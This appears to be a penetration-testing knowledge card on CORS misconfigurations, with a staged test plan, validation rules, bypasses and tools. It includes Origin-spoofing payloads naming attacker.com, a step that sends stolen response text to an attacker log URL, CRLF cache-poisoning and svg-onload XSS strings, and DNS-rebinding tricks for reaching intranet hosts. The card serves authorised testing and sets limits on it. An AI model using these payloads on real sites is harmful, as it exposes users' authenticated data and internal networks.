# CORS - Misconfigurations & Bypass

`pentesting-web/cors-bypass.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/cors-bypass.md)

> Weak CORS/ACAO policies let a malicious origin read authenticated cross-origin responses (steal data), and DNS rebinding / network-position tricks turn a victim browser into a proxy into internal apps.

## Fire when you see (fingerprints)
- Response header Access-Control-Allow-Origin reflecting the request Origin value
- Access-Control-Allow-Credentials: true present (prerequisite for most real attacks)
- ACAO: null accepted (dev whitelist)
- Regex/prefix/suffix/substring Origin validation (vulnerable to crafted hostnames)
- Missing Vary: Origin header (cacheable malicious response)
- Endpoints reflecting custom headers (e.g. X-User-id) into body
- JSONP-capable endpoints (accept callback= param, return application/javascript)
- Intranet/IP-authenticated apps reachable from victim's network
- Apps exposing sensitive JSON to authenticated XHR


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* replay an authenticated JSON request with `Origin: https://attacker.tld` added · *expect:* response echoes `Access-Control-Allow-Origin: https://attacker.tld` AND `Access-Control-Allow-Credentials: true` · *→* pass: P1 · fail: no reflection / no ACAC → still test null + regex shapes in P2, but note the reduced ceiling (reflected ACAO without ACAC, or `*`+creds, is browser-ignored = Low).
- [P0.2] *trigger:* controlled attacker page on `attacker.tld` + victim B session live in a browser · proxy on; baseline an authed data XHR capturing both the response body and the CORS headers.

**P1 · Surface mapping**
- [P1.1] enumerate endpoints returning sensitive JSON to credentialed XHR (account, orders, wallet/balance, API tokens, saved payment) — the read targets.
- [P1.2] enumerate Origin-validation shapes — exact-reflect, `null`-accepting, regex/prefix/suffix/substring, subdomain-whitelist (`*.example.com`).
- [P1.3] enumerate alternate channels + cache state — JSONP/`?callback=` endpoints, custom-header-reflecting endpoints (`X-User-id`), `Vary: Origin` presence/absence, and any IP/intranet-authenticated surface (for the rebind angle).

**P2 · Detection probes**
- [P2.1] *do:* send `Origin: https://attacker.tld`, then `Origin: null` · *expect:* ACAO reflects the arbitrary origin, or echoes `null`, with ACAC:true · *→* pass: P3 · fail: next probe.
- [P2.2] *do:* fuzz Origin with the suffix/prefix set in Payloads (`target.application_.arbitrary.com`, `}`/`` ` `` Safari forms, `example.com.{.attacker.com`) plus the RAW-added families — fake-relative absolute URLs and loopback/IP normalizations · *expect:* one crafted origin reflected with ACAC:true · *→* pass: P3.
- [P2.3] *do:* append `?callback=foo` to a data endpoint · *expect:* `application/javascript` wrapping the JSON as `foo({…})` = JSONP/XSSI read path · *→* pass: P4.3.
- [P2.4] *do:* check `Vary: Origin` absence and whether a reflected custom header (`X-User-id: <svg/onload…>`, see Payloads) persists · *expect:* reflection without `Vary: Origin` = cache-poison candidate · floor: confirm reflection + missing Vary on a single controlled request, STOP at the trend — never poison the shared production cache.

**P3 · Confirmation**
- [P3.1] *do:* baseline XHR from a random origin (expect no ACAC) vs the crafted/whitelisted origin (expect ACAO + ACAC:true); then from the attacker page run a `withCredentials` XHR against B's authed endpoint · *expect:* `responseText` of B's own data is readable cross-origin · *→* pass: P4 (one record = proof).

**P4 · Exploitation ladder**
- [P4.1] *do:* attacker page issues a `withCredentials` XHR, reads `responseText`, exfils (`location=/log?key=`+body) · *expect:* B's authenticated data retrieved cross-origin · floor: your own victim B; if any third-party PII appears, one redacted record then STOP.
- [P4.2] *do:* null-origin read — sandboxed iframe (`sandbox=allow-scripts`, `src=data:text/html,…`) issues the credentialed XHR · *expect:* the same read when the whitelist is `null`-based.
- [P4.3] *do:* JSONP/XSSI read — include the `?callback=` endpoint via `<script>` · *expect:* credentialed JSON delivered to the attacker callback with no CORS needed.

**P5 · Escalation & chaining**
- [P5.1] if only `*.example.com` is whitelisted, chain XSS on a whitelisted subdomain → CORS-read the API from the trusted origin (Related: xss, xssi); pivot: a readable XSS on any allow-listed host.
- [P5.2] *do:* cache-poison → stored XSS — client-side reflected-header without `Vary: Origin`, or server-side Origin-CRLF (`0x0d`) injecting `Content-Type …charset=UTF-7` (Payloads) · *expect:* persisted XSS → ATO · floor: controlled/low-volume, prove the primitive without degrading the shared cache; pivot to crlf-0d-0a + xss/iframes-in-xss-and-csp (Related).
- [P5.3] *do:* network-location-as-auth / DNS-rebinding (0.0.0.0, CNAME-to-internal, DoH) + a PNA preflight probe to reach IP-authenticated intranet/localhost · floor: rebind only against your OWN / in-scope internal host, never third-party ranges; re-test PNA (2024 Chrome changes) rather than assume · pivot to ssrf (Related).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline (benign origin, no ACAC) + modified (crafted origin, ACAO+ACAC:true) + the changed variable (the Origin header) + the attacker-page XHR `responseText` (console/screenshot) + raw req/resp + HAR. Run the 8-gate. Severity: cross-origin read of authed data = High; reflected ACAO without ACAC:true, or `*`+creds (not honored) = Low/Info — honest ceiling only.

**P7 · Write-back**
- record per-endpoint confirmed / refuted (ACAC:false everywhere) / blocked-by-control (PNA preflight enforced, strict exact-origin allowlist) + evidence ref to this card's `## Live results` and engagement memory; refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** from a page on the attacker origin, a clean-context validator issues a `withCredentials` XHR against the operator's OWN victim-B authed endpoint and **reads B's own data back in `responseText` cross-origin**, confirmed against two controls: a random/benign origin that receives NO `Access-Control-Allow-Credentials` (negative), and a logged-out replay (no session → denied). The crafted origin must be echoed in `Access-Control-Allow-Origin` WITH `Access-Control-Allow-Credentials: true`. Reading the body is the signal — not merely seeing the reflected ACAO header.
- **Success shapes:** reflected arbitrary `Origin` + ACAC:true · `Origin: null` accepted (read via sandboxed iframe `sandbox=allow-scripts`, `src=data:text/html,…`) · regex/parser-bypass origins (`_` Chrome/Firefox, `}`/`` ` ``/`{` Safari, `example.com.{.attacker.com`, fake-relative absolute URLs, loopback/IP normalizations) reflected + ACAC:true · JSONP/XSSI `?callback=` returning `application/javascript` (credentialed read, no CORS needed) · network-location-as-auth / DNS-rebinding reaching an IP-authed intranet host that returns a privileged response. True negatives (reduced ceiling, NOT a pass): reflected ACAO WITHOUT ACAC:true, or `*`+credentials (browsers do not honor it) = Low/Info.
- **Benign proof (floor):** your own victim B; one record of B's data read cross-origin = proof, then STOP; if any third-party PII appears, one redacted record then stop; cache-poison / rebind only on controlled, low-volume requests — never degrade the shared production cache, never rebind third-party ranges.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: cross-origin read of authenticated data = High; cache-poison → stored-XSS → ATO, or rebind reaching a privileged internal surface = Critical; reflected ACAO without ACAC:true / `*`+creds = Low/Info.
- **Fallback:** clean deterministic oracle (cross-origin `responseText` read of B's data + the two negative controls); for the rebind/internal-reach sub-case the signal is the privileged internal response observed; no LLM-judge needed.

**Dedup:** collapse-by-root-cause · key = the Origin-validation flaw shape (reflection / null-accept / regex-bypass) × its ACAO+ACAC behavior — the application's endpoints sharing one flawed CORS policy collapse to one finding + a count of sensitive endpoints exposed; genuinely distinct validation mechanisms count separately (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Send Origin: https://attacker.com and check if ACAO echoes it with ACAC:true
- Test Origin: null via sandboxed iframe (data:/srcdoc)
- Fuzz Origin with suffix/prefix tricks: target.application_.arbitrary.com (underscore, Chrome/Firefox), target.application}.arbitrary.com (Safari), example.com.{.attacker.com/
- Add callback= param to test JSONP fallback (bypasses CORS via <script>)
- Check for Vary: Origin absence to enable client-side cache poisoning
- Probe PNA preflight: Access-Control-Request-Private-Network / Access-Control-Allow-Private-Network
- Automated: Corsy, CORScanner, CorsMe, CorsOne, theftfuzzer, PortSwigger CORS bappstore


## Exploitation
- Reflected-Origin + ACAC:true: XHR withCredentials to victim endpoint, read responseText, exfil (location=/log?key=+responseText)
- null-origin whitelist: sandboxed iframe (sandbox=allow-scripts; src=data:text/html,<script>...</script>) issues credentialed XHR
- XSS on any whitelisted subdomain → pivot to CORS-read of provider.com
- Regex/special-char Origin bypass (underscores, braces, backticks, domain splitting)
- XSSI/JSONP: include endpoint via <script> with callback to read credentialed JSON cross-origin
- Server-side cache poisoning via Origin CRLF (IE/Edge 0x0d terminator) → inject Content-Type charset=UTF-7 → stored XSS
- Client-side cache poisoning: reflect malicious header (X-User-id: <svg onload=alert(1)>) without Vary:Origin, then navigate to cached response


## Escalation
- Network-location-as-auth: victim browser proxies attacker into IP-authenticated intranet apps (DNS-rebinding-like impact, simpler)
- DNS rebinding (TTL / cache flooding via service worker / multiple-A-record) to break SOP against internal/localhost services
- DNS rebinding over DoH works for Cloudflare/Google/OpenDNS resolvers; first-then-second flips in ~40-60s, multiple-answers <3s
- Beat provider rebind-protection: return 0.0.0.0 (routes to local on Linux/macOS) or CNAME to internal-only host (Firefox DoH falls back to OS resolver)
- Origin cache poisoning → stored XSS → account compromise


## Bypasses
- 0.0.0.0 to reach localhost on Linux/Mac (often not blocked as 'local')
- CNAME to localhost or to internal service (www.corporate.internal)
- Public IP of a local endpoint (router) sometimes granted when request originates from LAN
- Special-char domains: _ (Chrome/Firefox), } ` { (Safari), example.com.{.attacker.com
- Iframe + popup to bypass e.origin===window.origin checks
- CORS-escape / simple-cors-escape proxies (note: no victim creds sent)


## Payloads
```
Origin: https://attacker.com  → ACAO: https://attacker.com + ACAC: true
Origin: null  (via sandboxed iframe)
Origin: https://target.application_.arbitrary.com
Origin: https://target.application}.arbitrary.com (Safari)
https://example.com.{.attacker.com/ , .}.attacker.com/ , .`.attacker.com/
?callback=foo (JSONP)
Origin: z[0x0d]Content-Type: text/html; charset=UTF-7 (cache-poison XSS)
X-Custom-Header: <svg/onload=alert(1)> (client-side cache poison)
```


## Tools
- Corsy (s0md3v)
- CORScanner (chenjj)
- CorsMe (Shivangx01b)
- CorsOne (omranisecurity)
- theftfuzzer (lc)
- PortSwigger CORS bappstore plugins
- jsonp Burp plugin (kapytein)
- Singularity of Origin / DNSrebinder / rebind.it / lock.cmpxchg8b.com rebinder
- CORS-escape / simple-cors-escape


## Notes
- ACAO:* with ACAC:true is NOT honored by browsers — wildcard can't be combined with credentials; without ACAC:true, reflected Origin is usually low-impact
- CORS does not protect against CSRF (simple GET/POST sent directly), but can help
- PNA: use Private-Network header variants now, not Local-Network; Chrome PNA preflights on hold as of 2024-10-09, 0.0.0.0/8 treatment changed — re-test, don't assume
- Real protection: TLS on internal services, auth for data, validate Host header, PNA preflight


## Diagrams to review (not in text)
- `../images/image (284).png` — Advanced CORS exploitation diagram (regex/parser-discrepancy bypass); open to see which crafted-hostname shapes defeat validation while the browser treats attacker suffix as effective origin
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (284).png
- `../images/image (140).png` — AWS Route53 console showing a single A record with two IPs (one being 0.0.0.0) for DNS-rebinding; open to see the exact record config GoDaddy/Cloudflare reject but Route53 allows
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (140).png


## Related
- ssrf-server-side-request-forgery/README.md (DNS rebinding referenced from SSRF)
- ssrf-server-side-request-forgery/url-format-bypass.md
- xssi-cross-site-script-inclusion.md
- xss-cross-site-scripting/iframes-in-xss-and-csp.md
- PortSwigger URL Validation Bypass Cheat Sheet



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- PortSwigger cheat-sheet payload families beyond hostname-suffix tricks: RAW explicitly calls out (a) 'fake-relative absolute URLs' (browser-valid absolute URLs the app parses as relative) and (b) 'loopback/IP normalizations' (alt IPv4/IPv6 forms to defeat string blocks on localhost/127.0.0.1/metadata). CARD lists only underscore/brace/backtick/domain-splitting origin tricks. Add these two families to Bypasses/Payloads so a hunter fuzzing Origin doesn't stop at suffix shapes.
